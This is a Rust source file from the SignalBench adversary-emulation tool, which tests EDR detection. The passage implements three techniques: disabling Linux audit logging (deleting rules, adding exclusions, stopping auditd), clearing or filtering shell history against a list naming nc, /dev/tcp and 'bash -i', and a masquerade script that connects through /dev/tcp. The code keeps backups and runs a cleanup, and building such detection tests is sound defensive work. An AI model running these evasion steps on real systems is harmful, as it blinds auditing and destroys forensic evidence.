// SPDX-FileCopyrightText: GoCortexIO
// SPDX-License-Identifier: AGPL-3.0-or-later

use crate::config::TechniqueConfig;
use crate::safety::run_record;
use crate::techniques::{AttackTechnique, Matrix, SimulationResult, Technique, TechniqueParameter};
use crate::techniques::{CleanupFuture, ExecuteFuture};
use async_trait::async_trait;
use log::{info, warn};
use std::fs;
use std::io::Write;
use std::path::Path;
use std::time::Duration;
use crate::utils::bounded::Command;
use crate::utils::run_files::{
    head, param, read_regular, remove_artifacts, restorable, still_ours, trusted_dir, trusted_file,
    RunFiles, RunLog,
};
use uuid::Uuid;

const AUDIT_BACKUP: &str = "/tmp/signalbench_audit_backup.json";

/// T1562.002's result when root got no audit method to work (val110 PE-04:
/// "WARNING: No manipulation methods succeeded" was still success:true).
pub fn audit_outcome_without_methods(auditctl_present: bool, auditd_active: bool, backup: &str) -> (bool, String) {
    if !auditctl_present && !auditd_active {
        (
            true,
            format!("[UNAVAILABLE] auditd/auditctl not present - no audit system to manipulate. Backup saved to {backup}"),
        )
    } else {
        (
            false,
            format!("No audit manipulation method succeeded (auditctl present: {auditctl_present}, auditd active: {auditd_active}). Check logs. Backup saved to {backup}"),
        )
    }
}

/// T1070.003's result (val110 PE-05: "Successfully modified 0 history
/// files" was reported as a success).
pub fn history_clear_message(files_modified: usize, entries_removed: usize, method: &str, backup_dir: &str) -> String {
    if files_modified == 0 {
        format!("[UNAVAILABLE] No shell history files under $HOME - nothing to clear. Backups dir {backup_dir}")
    } else {
        format!("Successfully modified {files_modified} history files using method '{method}'. Removed {entries_removed} entries. Backups in {backup_dir}")
    }
}

/// The T1036-PROC masquerade script (val110 PE-02, PE-06).  `printf '%s'`,
/// not echo: the kernel keeps echo's newline in comm ("kworker\n").  The
/// connect runs in a forked subshell of the renamed child -- no execve, so
/// the socket's owner keeps the masqueraded comm -- with a watchdog; the
/// old `timeout 1 bash -c "exec 3<>..."` handed it to processes named bash.
///
/// Its files (the pid, the stage files) go into `dir`, the run's own.
pub fn masquerade_script(name: &str, sinkhole: &str, dir: &str) -> String {
    format!(
        r#"#!/bin/bash
echo $$ > {dir}/signalbench_masq_child.pid
printf '%s' '{name}' > /proc/self/comm

for child_name in kworker apache2 sshd crond; do
    (
        printf '%s' "$child_name" > /proc/self/comm 2>/dev/null
        # File write from a process appearing as kworker is anomalous
        echo "stage:$child_name" > "{dir}/signalbench_masq_$child_name" 2>/dev/null
        # TCP connect from a process appearing as kworker is the strong
        # signal: a forked subshell (same comm) holds the socket, briefly
        ( exec 3<>/dev/tcp/{sinkhole}/80 && read -r -t 1 -u 3 _ ) 2>/dev/null &
        c=$!
        sleep 1
        kill "$c" 2>/dev/null
        sleep 3
    ) &
done

sleep 5
rm -f {dir}/signalbench_masq_child.pid
wait
"#
    )
}

/// The T1106-IOURING reads that returned [OK], for the summary (val110
/// PE-12: it listed utmp and /root/.ssh/id_* even when those failed).
pub fn iouring_ok_reads(report: &[String]) -> Vec<String> {
    report
        .iter()
        .filter_map(|l| l.strip_prefix("[OK] "))
        .filter_map(|l| l.split_once(" io_uring read "))
        .filter_map(|(_, rest)| rest.split_once(':').map(|(p, _)| p.to_string()))
        .collect()
}

/// The start of a command's first output line, cut between characters: a
/// group called "domänen-benutzer" in `id`'s ended the run with a panic.
fn recon_preview(first_line: &str) -> String {
    if first_line.is_empty() {
        "<empty>".to_string()
    } else {
        head(first_line, 57)
    }
}

/// Where T1033 reads logged-in users: utmp where it exists, else the
/// wtmpdb database or logind's session files (stock Debian 13 has no utmp).
pub fn t1033_user_source() -> String {
    for p in ["/run/utmp", "/var/run/utmp", "/var/lib/wtmpdb/wtmp.db"] {
        if Path::new(p).exists() {
            return p.to_string();
        }
    }
    std::fs::read_dir("/run/systemd/sessions")
        .ok()
        .and_then(|rd| {
            rd.flatten()
                .map(|e| e.path())
                .find(|p| p.extension().is_none())
        })
        .map(|p| p.to_string_lossy().into_owned())
        .unwrap_or_else(|| "/var/run/utmp".to_string())
}

/// The exclusion rules T1562.002 adds after deleting the loaded ones, and
/// how its log names them.
const AUDIT_EXCLUSIONS: &[(&[&str], &str)] = &[
    (&["-a", "never,exit", "-F", "dir=/tmp"], "/tmp directory"),
    (&["-a", "never,exit", "-F", "dir=/var"], "/var directory"),
    (&["-a", "never,exit", "-F", "path=/etc/passwd", "-F", "perm=wa"], "/etc/passwd writes"),
    (&["-a", "never,exit", "-F", "path=/etc/shadow", "-F", "perm=wa"], "/etc/shadow writes"),
    (&["-a", "never,exit", "-S", "execve"], "execve syscalls"),
    (&["-a", "never,exit", "-S", "execveat"], "execveat syscalls"),
];

/// What T1562.002 writes to /etc/audit/audit.rules with modify_config=true.
const AUDIT_DISABLE_RULES: &str = r#"
## SignalBench T1562.002 - Audit Rules Disabled by GoCortex.io v1.5.13
## Original rules backed up to backup file
## WARNING: This generates file modification telemetry

# Delete all previous rules
-D

# Exclude /tmp directory (common staging location)
-a never,exit -F dir=/tmp

# Exclude /var directory
-a never,exit -F dir=/var

# Disable syscall auditing for process execution
-a never,exit -S execve
-a never,exit -S execveat

# Disable file auditing for sensitive locations
-a never,exit -F path=/etc/passwd -F perm=wa
-a never,exit -F path=/etc/shadow -F perm=wa
-a never,exit -F path=/etc/sudoers -F perm=wa
-a never,exit -F path=/etc/group -F perm=wa

# Disable command execution auditing (both architectures)
-a never,exit -F arch=b64 -S execve,execveat
-a never,exit -F arch=b32 -S execve,execveat

# Disable file operations auditing
-a never,exit -S open,openat,creat
-a never,exit -S unlink,unlinkat,rename,renameat
"#;

/// The artifact naming the file that holds what T1562.002 must put back.
const AUDIT_STATE: &str = "audit_state:";

/// The programs and the file T1562.002 works on; tests point them at
/// stand-ins.
struct AuditSystem {
    auditctl: Vec<String>,
    systemctl: Vec<String>,
    rules_file: String,
}

impl AuditSystem {
    fn host() -> Self {
        AuditSystem {
            auditctl: vec!["auditctl".into()],
            systemctl: vec!["systemctl".into()],
            rules_file: "/etc/audit/audit.rules".into(),
        }
    }

    async fn run(argv: &[String], args: &[&str]) -> std::io::Result<std::process::Output> {
        Command::new(&argv[0]).args(&argv[1..]).args(args).output().await
    }

    async fn auditctl(&self, args: &[&str]) -> std::io::Result<std::process::Output> {
        Self::run(&self.auditctl, args).await
    }

    async fn systemctl(&self, args: &[&str]) -> std::io::Result<std::process::Output> {
        Self::run(&self.systemctl, args).await
    }

    /// The loaded rules as `auditctl -l` lists them, or why they cannot be
    /// known.
    async fn rules(&self) -> Result<Vec<String>, String> {
        let out = self.auditctl(&["-l"]).await.map_err(|e| format!("auditctl -l: {e}"))?;
        if !out.status.success() {
            return Err(format!(
                "auditctl -l: {} {}",
                out.status,
                String::from_utf8_lossy(&out.stderr).trim()
            ));
        }
        Ok(String::from_utf8_lossy(&out.stdout)
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty() && !l.starts_with("No rules"))
            .map(str::to_string)
            .collect())
    }

    /// Change what `state` -- already written to disk -- says will be
    /// changed; what actually was, for the result.  Never an error: from
    /// here on the cleanup must run.
    async fn manipulate(&self, state: &serde_json::Value, log: &mut String) -> Vec<String> {
        let planned = |m: &str| {
            state["methods_used"].as_array().is_some_and(|a| a.iter().any(|v| v == m))
        };
        let mut done = Vec::new();
        if planned("auditctl_delete_rules") {
            log.push_str("METHOD 1: Enhanced auditctl manipulation\n");
            log.push_str("Executing: auditctl -D (delete ALL rules)...\n");
            match self.auditctl(&["-D"]).await {
                Ok(out) if out.status.success() => {
                    done.push("auditctl_delete_rules".to_string());
                    log.push_str("[OK] Successfully deleted all audit rules with auditctl -D\n");
                    log.push_str("\nAdding exclusion rules...\n");
                    for (args, what) in AUDIT_EXCLUSIONS {
                        match self.auditctl(args).await {
                            Ok(o) if o.status.success() => {
                                log.push_str(&format!("  [OK] Added exclusion for {what}\n"))
                            }
                            Ok(_) => log.push_str(&format!("  [FAIL] Failed to add {what} exclusion\n")),
                            Err(e) => {
                                log.push_str(&format!("  [FAIL] Error adding {what} exclusion: {e}\n"))
                            }
                        }
                    }
                }
                Ok(out) => log.push_str(&format!(
                    "[FAIL] Failed to delete rules: {}\n",
                    String::from_utf8_lossy(&out.stderr)
                )),
                Err(e) => log.push_str(&format!("[FAIL] Error executing auditctl: {e}\n")),
            }
        }
        if planned("service_stop") {
            log.push_str("\nMETHOD 2: Stopping auditd service\n");
            log.push_str("Executing: systemctl stop auditd...\n");
            match self.systemctl(&["stop", "auditd"]).await {
                Ok(out) if out.status.success() => {
                    done.push("service_stop".to_string());
                    log.push_str("[OK] Successfully stopped auditd service\n");
                    log.push_str("  WARNING: Service state change generates EDR telemetry!\n");
                }
                Ok(out) => log.push_str(&format!(
                    "[FAIL] Failed to stop service: {}\n",
                    String::from_utf8_lossy(&out.stderr)
                )),
                Err(e) => log.push_str(&format!("[FAIL] Error stopping service: {e}\n")),
            }
        }
        if planned("file_modification") {
            log.push_str("\nMETHOD 3: Direct modification of /etc/audit/audit.rules\n");
            log.push_str(&format!("Modifying {}...\n", self.rules_file));
            match fs::write(&self.rules_file, AUDIT_DISABLE_RULES) {
                Ok(()) => {
                    done.push("file_modification".to_string());
                    log.push_str(&format!("[OK] Successfully modified {}\n", self.rules_file));
                    log.push_str("  WARNING: File modification generates strong EDR signals!\n");
                }
                Err(e) => log.push_str(&format!("[FAIL] Failed to write to file: {e}\n")),
            }
        }
        done
    }

    /// Put back everything `state` says may have been changed, whether each
    /// change was made, half made or not made (each step gives the same
    /// result either way), and check it.  What could not be put back.
    async fn restore(&self, state: &serde_json::Value) -> Vec<String> {
        let mut problems = Vec::new();
        let planned = |m: &str| {
            state["methods_used"].as_array().is_some_and(|a| a.iter().any(|v| v == m))
        };
        if planned("file_modification") {
            info!("\n=== Restoring {} ===", self.rules_file);
            let backup = state["rules_file_backup"].as_str().unwrap_or_default();
            match crate::safety::restore_file_backup(Path::new(backup), Path::new(&self.rules_file)) {
                Ok(()) => info!("[OK] Successfully restored audit.rules file"),
                Err(e) => {
                    warn!("[FAIL] {} not restored from {backup}: {e}", self.rules_file);
                    problems.push(format!("{} not restored from {backup}: {e}", self.rules_file));
                }
            }
        }
        // auditd before the rules: starting it loads the ones on disk
        // (ExecStartPost=augenrules --load), in place of any loaded before
        if state["service_was_stopped"].as_bool().unwrap_or(false) {
            info!("\n=== Restarting Auditd Service ===");
            match self.systemctl(&["start", "auditd"]).await {
                Ok(out) if out.status.success() => info!("[OK] Successfully restarted auditd service"),
                Ok(out) => {
                    let stderr = String::from_utf8_lossy(&out.stderr);
                    warn!("[FAIL] Failed to restart auditd service: {stderr}");
                    problems.push(format!("auditd not restarted: {}", stderr.trim()));
                }
                Err(e) => {
                    warn!("[FAIL] Error restarting service: {e}");
                    problems.push(format!("auditd not restarted: {e}"));
                }
            }
        }
        if planned("auditctl_delete_rules") {
            info!("\n=== Restoring Audit Rules ===");
            if let Err(e) = self.restore_rules(state).await {
                warn!("[FAIL] {e}");
                problems.push(e);
            }
        }
        problems
    }

    /// Load the saved rules in place of whatever is loaded now, and compare.
    /// Nothing is made here, and nothing deleted before the file to load is
    /// known to be whole: made after `auditctl -D`, any user who could take
    /// its name or fill /tmp left the host with no audit rules.
    async fn restore_rules(&self, state: &serde_json::Value) -> Result<(), String> {
        let saved: Vec<&str> = state["original_rules"]
            .as_str()
            .unwrap_or_default()
            .lines()
            .map(str::trim)
            .filter(|l| !l.is_empty() && !l.starts_with("No rules"))
            .collect();
        if self.rules().await.is_ok_and(|now| now == saved) {
            info!("[OK] The audit rules are the saved ones ({} loaded)", saved.len());
            return Ok(());
        }
        let file = state["reload_file"].as_str().unwrap_or_default();
        if !saved.is_empty() {
            let content = read_regular(Path::new(file), 64 * 1024 * 1024)
                .map_err(|e| format!("audit rules not restored: {file:?}: {e}; the loaded rules were left"))?;
            if content != reload_text(&saved.join("\n")) {
                return Err(format!("audit rules not restored: {file} is not whole; the loaded rules were left"));
            }
        }
        info!("Clearing current (malicious) audit rules...");
        let _ = self.auditctl(&["-D"]).await;
        if !saved.is_empty() {
            info!("Restoring {} audit rules...", saved.len());
            match self.auditctl(&["-R", file]).await {
                Ok(out) if out.status.success() => {}
                Ok(_) => return Err("audit rules not all restored (auditctl -R failed)".to_string()),
                Err(e) => return Err(format!("audit rules not restored: {e}")),
            }
        }
        let now = self.rules().await.map_err(|e| format!("audit rules not checked: {e}"))?;
        if now != saved {
            return Err(format!(
                "audit rules not all restored: {} loaded, {} were before",
                now.len(),
                saved.len()
            ));
        }
        info!("[OK] Successfully restored audit rules ({} loaded)", now.len());
        Ok(())
    }
}

/// What `auditctl -R` reads to load `rules`, one a line.
fn reload_text(rules: &str) -> String {
    format!("{rules}\n")
}

/// Save the rules file for the cleanup in `work_dir`; Err when it could not
/// be put back -- a link, a file with a second name -- and so must not be
/// overwritten either.
fn save_rules_file(run: &mut RunFiles, rules_file: &str, work_dir: &str) -> Result<String, String> {
    restorable(Path::new(rules_file))?;
    let copy = format!("{work_dir}/audit.rules.backup");
    drop(run.create(&copy)?);
    crate::safety::copy_backup_preserving_times(Path::new(rules_file), Path::new(&copy))
        .map_err(|e| e.to_string())?;
    Ok(copy)
}

/// Where the state is saved: in the run's private directory, unless a path
/// is named that is not the documented default itself.
fn audit_state_path(requested: Option<String>, work_dir: &str) -> String {
    requested
        .filter(|r| r != AUDIT_BACKUP)
        .unwrap_or_else(|| format!("{work_dir}/signalbench_audit_backup.json"))
}

pub struct DisableAuditLogs {}

#[async_trait]
impl AttackTechnique for DisableAuditLogs {
    fn info(&self) -> Technique {
        Technique {
            id: "T1562.002".to_string(),
            name: "Disable Linux Audit Logs".to_string(),
            description: "Audit system manipulation - combines multiple methods to disable Linux audit logging when running as root. Executes auditctl to delete ALL rules and add exclusions for /tmp and /var, optionally stops auditd service completely, and can directly modify /etc/audit/audit.rules. Uses multiple simultaneous manipulation techniques for maximum EDR detection. The loaded rules are saved first (nothing is changed that could not be), and cleanup loads them again and compares. Requires root privileges.".to_string(),
            category: "defense_evasion".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "backup_file".to_string(),
                    description: "Path to save backup of original audit state. Default: signalbench_audit_backup.json in the run's private directory, /tmp/signalbench_audit_<random>. A path you name is refused if anything is there, or if another user could replace it".to_string(),
                    required: false,
                    default: Some(AUDIT_BACKUP.to_string()),
                },
                TechniqueParameter {
                    name: "disable_service".to_string(),
                    description: "Stop the auditd service completely (default: true when root, generates systemctl telemetry)".to_string(),
                    required: false,
                    default: Some("true".to_string()),
                },
                TechniqueParameter {
                    name: "modify_config".to_string(),
                    description: "Directly modify /etc/audit/audit.rules file (default: false, direct file modification)".to_string(),
                    required: false,
                    default: Some("false".to_string()),
                },
            ],
            detection: "Monitor for: (1) auditctl rule deletions and suspicious exclusion rules, (2) systemctl stop/disable commands against auditd, (3) modifications to /etc/audit/audit.rules, (4) sudden loss of audit telemetry, (5) service state changes from active to inactive. EDR systems should detect multiple simultaneous audit manipulation methods.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["root".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let requested_backup = param(config, "backup_file");

            let disable_service = config
                .parameters
                .get("disable_service")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";

            let modify_config = config
                .parameters
                .get("modify_config")
                .unwrap_or(&"false".to_string())
                .to_lowercase()
                == "true";

            // Check if running as root
            let is_root = unsafe { libc::geteuid() == 0 };

            if dry_run {
                info!("[DRY RUN] Would check auditd status and manipulate audit system");
                info!("[DRY RUN] Running as root: {is_root}");
                info!("[DRY RUN] disable_service: {disable_service}");
                info!("[DRY RUN] modify_config: {modify_config}");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: format!("DRY RUN: Would manipulate audit system (root: {is_root}, disable_service: {disable_service}, modify_config: {modify_config})"),
                    artifacts: vec![requested_backup.unwrap_or_else(|| AUDIT_BACKUP.to_string())],
                    cleanup_required: false,
                });
            }

            let system = AuditSystem::host();
            let mut manipulation_log = String::new();
            // The backup holds what root loads and writes back at cleanup:
            // in a directory of this run's own (rc safety S19: it was the
            // fixed /tmp/signalbench_audit_backup.json).
            let mut run = RunFiles::new();
            let work_dir = run.dir(None, "/tmp/signalbench_audit")?;
            let backup_file = audit_state_path(requested_backup, &work_dir);

            // Check if auditd is running
            manipulation_log.push_str("=== Audit System Status Check ===\n");
            let auditd_running = system
                .systemctl(&["is-active", "auditd"])
                .await
                .map(|output| output.status.success())
                .unwrap_or(false);

            manipulation_log.push_str(&format!("Auditd service running: {auditd_running}\n"));
            manipulation_log.push_str(&format!("Running as root: {is_root}\n"));

            // Check for auditctl
            let auditctl_exists =
                Path::new("/sbin/auditctl").exists() || Path::new("/usr/sbin/auditctl").exists();
            manipulation_log.push_str(&format!("auditctl available: {auditctl_exists}\n\n"));

            // Backup current audit state.  A method whose original state
            // cannot be saved is not used, and the state is on disk before
            // the first change: an interrupted run is put back from it.
            manipulation_log.push_str("=== Backing Up Original Audit State ===\n");
            let mut planned: Vec<&str> = Vec::new();
            let mut original_rules = String::new();
            let mut reload_file: Option<String> = None;
            let mut rules_file_backup: Option<String> = None;
            if is_root {
                if auditctl_exists {
                    // The file the cleanup loads them from is made now, while
                    // they are still loaded: root loads what it says.
                    let file = format!("{work_dir}/signalbench_restore.rules");
                    let saved = system.rules().await.and_then(|rules| {
                        run.write(&file, reload_text(&rules.join("\n")).as_bytes()).map(|()| rules)
                    });
                    match saved {
                        Ok(rules) => {
                            manipulation_log
                                .push_str(&format!("Backed up {} audit rules\n", rules.len()));
                            original_rules = rules.join("\n");
                            reload_file = Some(file);
                            planned.push("auditctl_delete_rules");
                        }
                        Err(e) => manipulation_log
                            .push_str(&format!("Rules not saved, so not deleted: {e}\n")),
                    }
                }
                if disable_service && auditd_running {
                    planned.push("service_stop");
                }
                if modify_config && Path::new(&system.rules_file).exists() {
                    match save_rules_file(&mut run, &system.rules_file, &work_dir) {
                        Ok(copy) => {
                            manipulation_log.push_str(&format!("Backed up {}\n", system.rules_file));
                            rules_file_backup = Some(copy);
                            planned.push("file_modification");
                        }
                        Err(e) => manipulation_log.push_str(&format!(
                            "{} not saved, so not modified: {e}\n",
                            system.rules_file
                        )),
                    }
                }
            } else {
                planned.push("simulation_only");
            }
            let state = serde_json::json!({
                "timestamp": chrono::Local::now().to_rfc3339(),
                "auditd_running": auditd_running,
                "is_root": is_root,
                "service_was_stopped": planned.contains(&"service_stop"),
                "original_rules": original_rules,
                "reload_file": reload_file,
                "rules_file_backup": rules_file_backup,
                "methods_used": planned,
                "disable_service_param": disable_service,
                "modify_config_param": modify_config,
            });
            run.write(&backup_file, format!("{state:#}\n").as_bytes())?;
            manipulation_log.push('\n');

            // The files are the cleanup's from here on: whatever happens next,
            // the state saved above is not removed before it is restored.
            let sim_log = if is_root {
                None
            } else {
                Some(run.create(&format!("{work_dir}/signalbench_audit_simulation.log"))?)
            };
            let mut artifacts = vec![format!("{AUDIT_STATE}{backup_file}")];
            artifacts.extend(run.finish());
            artifacts.iter().for_each(run_record::register);

            // Audit System Manipulation (only if root); nothing returns an
            // error from here on
            let methods_used = if is_root {
                manipulation_log.push_str("=== Audit Manipulation (ROOT) ===\n");
                manipulation_log.push_str(&format!("Configuration: disable_service={disable_service}, modify_config={modify_config}\n\n"));
                system.manipulate(&state, &mut manipulation_log).await
            } else {
                manipulation_log.push_str("=== NOT RUNNING AS ROOT ===\n");
                manipulation_log.push_str("Audit manipulation requires root privileges.\n");
                manipulation_log.push_str("Only creating simulation telemetry.\n\n");
                if let Some(mut sim_log) = sim_log {
                    let _ = writeln!(
                        sim_log,
                        "=== SignalBench Audit Manipulation Simulation ===\n\
                         NOT running as root - simulation only\n\n\
                         To perform real manipulation, run as root:\n  \
                         sudo signalbench run T1562.002"
                    );
                }
                vec!["simulation_only".to_string()]
            };
            let service_was_stopped = methods_used.iter().any(|m| m == "service_stop");

            manipulation_log.push_str("\n=== Audit Manipulation Summary ===\n");
            manipulation_log.push_str(&format!("Methods used: {}\n", methods_used.join(", ")));
            manipulation_log.push_str(&format!("Service was stopped: {service_was_stopped}\n"));
            manipulation_log.push_str(&format!("Backup file: {backup_file}\n"));

            info!("{manipulation_log}");

            let (success, success_msg) = if is_root {
                if methods_used.is_empty() {
                    let auditctl_present = crate::utils::is_command_available("auditctl").await;
                    let auditd_active = system
                        .systemctl(&["is-active", "--quiet", "auditd"])
                        .await
                        .map(|o| o.status.success())
                        .unwrap_or(false);
                    audit_outcome_without_methods(auditctl_present, auditd_active, &backup_file)
                } else {
                    (true, format!("Audit manipulation completed using {} method(s): {}. Service stopped: {}. Backup: {backup_file}", 
                            methods_used.len(), methods_used.join(", "), service_was_stopped))
                }
            } else {
                (true, format!("Simulation only (not root). Created telemetry without actual manipulation. Backup: {backup_file}"))
            };

            Ok(SimulationResult {
                technique_id: self.info().id,
                success,
                message: success_msg,
                artifacts,
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move { audit_cleanup(&AuditSystem::host(), artifacts).await })
    }
}

/// Put the audit system back from the state file, then remove the run's
/// files -- none of them when something was not put back: the backup is all
/// there is (val110 G-1 audit).
async fn audit_cleanup(system: &AuditSystem, artifacts: &[String]) -> Result<(), String> {
    info!("=== Restoring Audit System ===");
    let state_file = artifacts
        .iter()
        .find_map(|a| a.strip_prefix(AUDIT_STATE))
        .or_else(|| artifacts.iter().map(String::as_str).find(|a| a.ends_with("backup.json")));
    let files: Vec<String> =
        artifacts.iter().filter(|a| !a.starts_with(AUDIT_STATE)).cloned().collect();
    let Some(state_file) = state_file else {
        return remove_artifacts(&files);
    };
    let state: serde_json::Value = fs::read_to_string(state_file)
        .map_err(|e| e.to_string())
        .and_then(|c| serde_json::from_str(&c).map_err(|e| e.to_string()))
        .map_err(|e| format!("cannot read the audit backup {state_file}: {e}"))?;
    let changed = state["methods_used"]
        .as_array()
        .is_some_and(|a| a.iter().any(|m| m != "simulation_only"));
    if changed {
        if unsafe { libc::geteuid() } != 0 && system.auditctl == ["auditctl"] {
            warn!("Run cleanup with sudo to properly restore audit configuration");
            return Err(format!(
                "not root: the audit system was not restored; the backup {state_file} is kept"
            ));
        }
        let problems = system.restore(&state).await;
        if !problems.is_empty() {
            warn!("Keeping the audit backup {state_file}: it holds what was not restored");
            return Err(format!("{}; the backup {state_file} is kept", problems.join("; ")));
        }
    } else {
        info!("Simulation only - no restoration needed");
    }
    remove_artifacts(&files)?;
    info!("=== Audit System Restoration Complete ===");
    Ok(())
}

/// Shell history lines T1070.003's 'filter' takes out.
const HISTORY_PATTERNS: [&str; 10] = [
    "ssh", "sudo", "wget", "curl", "nc", "bash -i", "/dev/tcp", "base64", "python -c", "perl -e",
];

/// One history file T1070.003 rewrites.  Its entry -- where the backup is --
/// is in the run's list, on disk, before the file is touched.
struct HistoryChange {
    entries: usize,
    removed: usize,
    samples: Vec<String>,
}

/// Rewrite one history file, its backup in `backup_dir` first.  Only this
/// user's own regular file in a directory nobody else can change: a link
/// (~/.bash_history -> /dev/null, or one another user made under a HOME
/// sudo kept) is left alone.  Ok(None): nothing was touched.  Err: the file
/// is as it was, or the caller undoes it from the backup recorded.
fn clear_history_file(
    path: &str,
    backup: &str,
    truncate: bool,
    record: &mut dyn FnMut() -> Result<(), String>,
) -> Result<Option<HistoryChange>, String> {
    use std::os::unix::fs::{MetadataExt, OpenOptionsExt};
    let meta = fs::symlink_metadata(path).map_err(|e| e.to_string())?;
    let parent = Path::new(path).parent().unwrap_or(Path::new("/"));
    if !meta.is_file()
        || meta.nlink() != 1
        || meta.uid() != unsafe { libc::geteuid() }
        || trusted_dir(parent).is_err()
    {
        return Ok(None);
    }
    // Not always UTF-8 (zsh metafies): bytes in, bytes out
    let original = fs::read(path).map_err(|e| format!("Failed to read {path}: {e}"))?;
    let body = original.strip_suffix(b"\n").unwrap_or(&original);
    let lines: Vec<&[u8]> = if original.is_empty() {
        Vec::new()
    } else {
        body.split(|b| *b == b'\n').collect()
    };
    let suspicious = |line: &[u8]| {
        let text = String::from_utf8_lossy(line);
        HISTORY_PATTERNS.iter().any(|p| text.contains(p))
    };
    let (kept, removed): (Vec<&[u8]>, Vec<&[u8]>) = if truncate {
        (Vec::new(), lines.clone())
    } else {
        lines.iter().copied().partition(|l| !suspicious(l))
    };
    let mut content = kept.join(&b'\n');
    if !content.is_empty() {
        content.push(b'\n');
    }
    drop(
        crate::safety::workdir::create_private_file(Path::new(backup))
            .map_err(|e| format!("Failed to backup {path}: {e}"))?,
    );
    crate::safety::copy_backup_preserving_times(Path::new(path), Path::new(backup))
        .map_err(|e| format!("Failed to backup {path}: {e}"))?;
    record()?;
    // Truncated and rewritten in place, as the technique is meant to look
    fs::OpenOptions::new()
        .write(true)
        .truncate(true)
        .custom_flags(libc::O_NOFOLLOW)
        .open(path)
        .and_then(|mut f| f.write_all(&content))
        .map_err(|e| format!("Failed to write modified content to {path}: {e}"))?;
    Ok(Some(HistoryChange {
        entries: lines.len(),
        removed: removed.len(),
        samples: removed.iter().take(10).map(|l| String::from_utf8_lossy(l).into_owned()).collect(),
    }))
}

/// Replace a file of the run's own in one rename: a full disk leaves the old
/// list, never half of one.
fn rewrite_whole(path: &str, content: &str) -> Result<(), String> {
    let dir = Path::new(path).parent().unwrap_or(Path::new("/"));
    tempfile::NamedTempFile::new_in(dir)
        .and_then(|mut f| f.write_all(content.as_bytes()).map(|()| f))
        .and_then(|f| f.persist(path).map(drop).map_err(|e| e.error))
        .map_err(|e| format!("Failed to write {path}: {e}"))
}

/// Put every history file the run's list names back from its backup.  Err
/// names each that was not; its backup stays.
fn restore_histories(list: &str) -> Result<(), String> {
    let data: serde_json::Value = fs::read_to_string(list)
        .map_err(|e| e.to_string())
        .and_then(|c| serde_json::from_str(&c).map_err(|e| e.to_string()))
        .map_err(|e| format!("cannot read {list}: {e}"))?;
    let files = data["files_modified"].as_array().cloned().unwrap_or_default();
    info!("Restoring {} history files from backup...", files.len());
    let mut problems = Vec::new();
    for file in &files {
        let path = file["path"].as_str().unwrap_or_default();
        let backup = file["backup_path"].as_str().unwrap_or_default();
        // one rename, with the original's content, mode, group and times
        match crate::safety::restore_file_backup(Path::new(backup), Path::new(path)) {
            Ok(()) => info!("  [OK] Restored: {path}"),
            Err(e) => {
                warn!("  [FAIL] Failed to restore {path}: {e}");
                problems.push(format!("{path} not restored from {backup}: {e}"));
            }
        }
    }
    if problems.is_empty() {
        Ok(())
    } else {
        Err(problems.join("; "))
    }
}

pub struct ClearBashHistory {}

#[async_trait]
impl AttackTechnique for ClearBashHistory {
    fn info(&self) -> Technique {
        Technique {
            id: "T1070.003".to_string(),
            name: "Clear Command History".to_string(),
            description: "REAL shell history manipulation - backs up and modifies multiple shell history files (.bash_history, .zsh_history, .python_history, etc.) by either truncating them or removing suspicious command patterns. Only history files of the user running it are changed, their backups and the log are owner-only, and every file is put back at cleanup or when the run ends in an error. Generates file modification telemetry detectable by EDR systems monitoring history tampering.".to_string(),
            category: "defense_evasion".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "clear_method".to_string(),
                    description: "Method to clear history: 'truncate' (clear all) or 'filter' (remove suspicious patterns)".to_string(),
                    required: false,
                    default: Some("filter".to_string()),
                },
            ],
            detection: "Monitor for history file modifications, truncation events, inode changes, and unusual access patterns to shell history files. EDR systems typically alert on history file tampering.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let session_id = Uuid::new_v4().to_string()[..8].to_string();

            let clear_method = config
                .parameters
                .get("clear_method")
                .unwrap_or(&"filter".to_string())
                .clone();

            let home = std::env::var("HOME").unwrap_or_else(|_| ".".to_string());

            // History files to target
            let history_files = vec![
                format!("{home}/.bash_history"),
                format!("{home}/.zsh_history"),
                format!("{home}/.python_history"),
                format!("{home}/.lesshst"),
                format!("{home}/.mysql_history"),
                format!("{home}/.psql_history"),
            ];

            if dry_run {
                info!("[DRY RUN] Would modify shell history files using method: {clear_method}");
                info!("[DRY RUN] Target files: {}", history_files.join(", "));
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: format!(
                        "DRY RUN: Would clear history files using method {clear_method}"
                    ),
                    artifacts: vec!["/tmp/signalbench_history_backup_<random>".to_string()],
                    cleanup_required: false,
                });
            }

            // The backups, the list of them and the log, which quotes removed
            // lines, are this user's alone (rc safety S8: root's history
            // lines were in a 0644 log in /tmp).
            let mut run = RunFiles::new();
            let backup_dir = run.dir(None, "/tmp/signalbench_history_backup")?;
            let clear_log = format!("{backup_dir}/signalbench_history_clear_{session_id}.log");
            let artifacts_json = format!("{backup_dir}/signalbench_history_artifacts_{session_id}.json");
            info!("Created backup directory: {backup_dir}");
            let mut log_file = RunLog::new(run.create(&clear_log)?);

            writeln!(log_file, "=== SignalBench T1070.003 Clear Command History ===").unwrap();
            writeln!(log_file, "Session ID: {session_id}").unwrap();
            writeln!(log_file, "Timestamp: {}", chrono::Local::now().to_rfc3339()).unwrap();
            writeln!(log_file, "Clear method: {clear_method}").unwrap();
            writeln!(log_file, "Backup directory: {backup_dir}\n").unwrap();

            let mut artifacts_data = serde_json::json!({
                "session_id": session_id,
                "timestamp": chrono::Local::now().to_rfc3339(),
                "clear_method": clear_method,
                "backup_directory": backup_dir,
                "files_modified": [],
            });
